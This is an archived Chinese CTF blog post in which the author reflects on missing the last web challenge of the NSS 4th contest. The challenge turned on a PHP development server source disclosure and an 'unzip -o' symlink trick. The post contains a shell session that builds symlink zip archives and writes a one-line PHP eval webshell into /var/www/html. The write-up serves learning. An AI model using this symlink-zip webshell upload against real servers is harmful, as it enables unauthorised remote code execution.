---
title: 从NSS4th看学习现状
author: Kwansh_RL
blog_name: Kwansh_RL's blog
blog_url: https://3a0.top/
source_url: https://3a0.top/p/%E4%BB%8Enss4th%E7%9C%8B%E5%AD%A6%E4%B9%A0%E7%8E%B0%E7%8A%B6
published_at: '2025-08-25'
archived_at: '2027-01-02'
category: 99-uncategorized
tags:
- Cyberspace Security
- CTF
- Web Security
- AI Security
- Penetration Testing
- 复现
- 赛题
summary: 知识的拓展面太浅，仍然是当今的一大阻碍
license: 版权归原作者所有
content_hash: sha256:f4cac33ba0707a85ee34026f755c13a8377fa22796bf5d0826da5f51819dbdc1
---

> **原文标题**：从NSS4th看学习现状
> **作者 / 博客**：Kwansh_RL（[Kwansh_RL's blog](https://3a0.top/)）
> **原文链接**：<https://3a0.top/p/%E4%BB%8Enss4th%E7%9C%8B%E5%AD%A6%E4%B9%A0%E7%8E%B0%E7%8A%B6>
> **发布日期**：2025-08-25 ｜ **归档日期**：2027-01-02
> **版权声明**：本文归档仅用于网络安全技术学习与防原链接失效备份，版权归原作者所有。如原作者不希望被收录，请提交 Issue，我们将第一时间移除。

---

本次我们队web差最后一题就能AK，web整体上不难，但是最后一题仍然是阻碍了我们AK的步伐，我也是在电脑屏幕前面大眼瞪小眼了很久，赛后还是去问了恩师，才知道了php development server 源码泄露漏洞
(这里必须笑话我自己了，当时0解的时候上了个hint: php -S,我当时以为这里就是提示说是用php -S起的web服务而已，结果赛后发现php development server这个漏洞的起因就是用php -S才造成的，这个洞甚至问AI，AI都会知道(附上DS老师的截图))

![alt text](./images/01.webp)

那我也是挺犯蠢的，但有的题就是这样，你事先不了解题目也根本不会有那个方向的思路

接下来贴两篇相关的文章

1. 通过这篇文章的方法读取源码
   <https://buaq.net/go-147962.html>

   ![alt text](./images/02.webp)
2. 看到unzip -o这个经典的操作，直接按照这个做法创建软接，上马
   <https://0ran9e.fun/2024/09/02/%E6%AF%8F%E6%97%A5%E4%B8%80%E9%A2%98/2023ciscn-Unzip/>

```bash
 mkdir aa
 cd aa
 ln -s /var/www/html link
 zip -symlinks link.zip link
        zip warning: Unable to read number (must start with digit): ymlinks

 zip error: Invalid command arguments (bad split size:  'ymlinks')
 zip --symlinks link.zip link
  adding: link (stored 0%)
 ls
link  link.zip
 rm link
 mkdir link
 cd link
 echo "<?php eval($_POST[1]);?>" >shell.php
 cd ..
 zip -r link1.zip ./link
  adding: link/ (stored 0%)
  adding: link/shell.php (stored 0%)
 ls
link  link.zip  link1.zip
 rm link1.zip
 zip -r link1.zip ./*
  adding: link/ (stored 0%)
  adding: link/shell.php (stored 0%)
  adding: link.zip (stored 0%)
   ls
link  link.zip  link1.zip
```

操作完之后先传link.zip，创建一个软连接将某个目录连接到另一个目录或者文件下
然后我们创建同名文件夹link，在文件夹里创建木马文件，在使在解压后能够覆盖link文件即/var/www/html目录，可以实现把木马解压到/var/www/html目录getshell

link.zip传完之后即可传link1.zip，就可以访问shell.php读flag了

复现出来的时候直接软了(没绷住)
从这题来看，目前的知识的拓展面还是太浅了，是现在学习的一大阻碍，所以还是得多做题
